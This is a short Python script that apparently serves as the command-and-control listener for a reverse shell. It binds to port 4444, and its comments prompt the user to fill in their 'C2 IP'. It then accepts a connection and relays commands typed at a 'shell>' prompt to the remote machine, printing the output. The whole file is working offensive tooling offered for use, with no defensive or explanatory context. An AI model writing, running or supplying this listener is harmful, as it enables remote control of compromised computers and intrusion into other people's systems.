import socket
import sys

HOST = "0.0.0.0" # <-- Your C2 IP here
PORT = 4444      # <-- Your C2 port here

def listen():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((HOST, PORT))
    s.listen(1)
    print(f"[+] Listening on {HOST}:{PORT}")
    conn, addr = s.accept()
    print(f"[+] Connection from {addr}")
    while True:
        cmd = input("shell> ")
        if not cmd:
            continue
        conn.send(cmd.encode())
        if cmd.lower() == "exit":
            break
        try:
            data = conn.recv(4096).decode("utf-8", errors="ignore")
            print(data, end="")
        except:
            break
    conn.close()
    s.close()

if __name__ == "__main__":
    listen()